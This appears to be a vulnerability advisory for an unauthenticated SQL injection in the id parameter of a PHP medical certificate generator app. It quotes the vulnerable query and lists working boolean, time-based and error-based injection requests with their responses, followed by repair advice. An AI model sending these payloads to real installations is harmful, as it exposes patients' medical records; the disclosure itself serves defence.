# SourceCodester Medical Certificate Generator App using PHP and MySQL 1.0 /index.php?page=manage_record&id= SQL injection (Unauthenticated)

# NAME OF AFFECTED PRODUCT(S)

- Medical Certificate Generator App using PHP and MySQL

## Vendor Homepage

- https://www.sourcecodester.com/php/16105/medical-certificate-generator-app-using-php-and-mysql-free-download.html

# AFFECTED AND/OR FIXED VERSION(S)

## submitter

- qwer1230011108

## Vulnerable File

- /manage_record.php (loaded via index.php?page=)

## VERSION(S)

- 1.0 (current public download, 2026-12)

## Software Link

- https://www.sourcecodester.com/download-code?nid=16105

# PROBLEM TYPE

## Vulnerable Type

- SQL injection (Unauthenticated, boolean-based, time-based and error-based) — CWE-89

## Root Cause

- A SQL injection vulnerability was found in the 'Medical Certificate Generator App using PHP and MySQL' project. The `index.php` router loads any `page=` fragment without an authentication check, and manage_record.php interpolates the `id` GET parameter directly into quoted SQL:

```php
// manage_record.php:3
$qry = $conn->query("SELECT * FROM `med_cert_info` where id = '{$_GET['id']}'");
```

## Impact

- Attackers can extract the full database without any credentials — patient/certificate records containing medical personal data — via blind and error-based injection, posing a serious threat to medical data privacy.

# DESCRIPTION

- During the security review of "Medical Certificate Generator App using PHP and MySQL", a critical SQL injection vulnerability was discovered in the record management fragment reachable through the unauthenticated `index.php?page=` router. The `id` parameter is concatenated into the query without parameter binding. Immediate remedial measures are needed.

# No login or authorization is required to exploit this vulnerability

# Vulnerability details and POC

## Vulnerable location:

- `id` parameter (GET) via `index.php?page=manage_record`

## Payload:

```
GET /index.php?page=manage_record&id=1' AND '1'='1  -> 22295 bytes (TRUE)
GET /index.php?page=manage_record&id=1' AND '1'='2  -> 22065 bytes (FALSE)
GET /index.php?page=manage_record&id=1' AND SLEEP(5)-- -  -> 5.06s elapsed
GET /index.php?page=manage_record&id=1' AND extractvalue(1,concat(0x7e,(SELECT version()),0x7e))-- -
   -> XPATH error echoes: ~8.0.12~
```

Local instance http://127.0.0.1:8169/ — no cookies sent, all requests to 127.0.0.1 only.

## The following are screenshots of some specific information obtained from testing and running with the verification script:

```bash
    python -I scripts/_mcg_poc.py
```

![未认证访问 manage_record 表单（真实系统页面）](img/f01-manage-record-unauth.png)

# Suggested repair

1. **Use prepared statements and parameter binding** for the id lookup.
2. **Authenticate the router:** the record management fragment must require a session.
3. **Input validation:** cast ids to integers.
4. **Regular security audits** of the shared template family.
